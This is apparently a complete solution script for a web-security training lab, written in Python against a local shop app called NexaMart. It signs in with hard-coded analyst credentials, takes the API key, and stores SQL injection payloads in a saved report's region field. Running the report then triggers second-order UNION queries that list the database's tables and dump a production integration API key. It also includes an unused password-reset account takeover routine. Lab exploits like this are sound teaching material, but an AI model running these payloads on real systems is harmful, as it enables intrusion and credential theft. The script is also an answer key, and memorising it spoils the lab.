#!/usr/bin/env python3
"""REST-INS-02: Saved reports in the analyst API. Complete solution script.

Reads the Helpdesk Sync production API key through the analysts' saved reports: the back office's Reports page
documents the API (analysts only), a report's region is stored safely, and running the report concatenates it,
so a UNION reads any table.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


ANALYST = ("riley.chen", "Insights!24")


def solve(shop, args):
    # 1. Page: the analyst's back office documents the saved-reports API.
    sign_in(shop, *ANALYST)
    if "/api/v2/reports/saved" not in shop.request("GET", "/admin/reports")[2]:
        raise Failed("the Reports page does not describe the saved-reports API")
    key = api_key(shop)

    # 2. API: save a report, then run it.
    def run(region):
        status, _, saved, _ = call(shop, "POST", "/api/v2/reports/saved", key,
                                   {"name": "Regional check", "metric": "revenue", "region": region})
        if status != 201:
            raise Failed(f"the report was not saved ({status})")
        status, _, data, _ = call(shop, "GET", saved["run"], key)
        return status, (data or {}).get("rows") or []

    print("TX:", run("TX")[1][:2], file=sys.stderr)
    # 3. The stored region is concatenated when the report runs (second order).
    if run("TX'")[0] != 500:
        raise Failed("the stored region is not concatenated")
    for n in (1, 2, 3, 4):
        status, rows = run("x' UNION SELECT " + ",".join(["'a'"] + ["1"] * (n - 1)) + "-- -")
        if status == 200 and rows:
            break
    else:
        raise Failed("no UNION result")
    print("columns:", n, file=sys.stderr)
    # 4. UNION: the tables, then the integration keys.
    _, rows = run("x' UNION SELECT table_name,1,1 FROM information_schema.tables WHERE table_schema=DATABASE()-- -")
    if "kb_integrations" not in {r["label"] for r in rows}:
        raise Failed("kb_integrations not found")
    _, rows = run("x' UNION SELECT CONCAT(provider,':',environment,':',api_key),1,1 FROM kb_integrations-- -")
    found = [r["label"].rsplit(":", 1)[1] for r in rows if ":hdsync_prod_" in str(r["label"])]
    if not found:
        raise Failed("no production key")
    return f"Helpdesk Sync production key {found[0]}"


if __name__ == "__main__":
    main(solve)
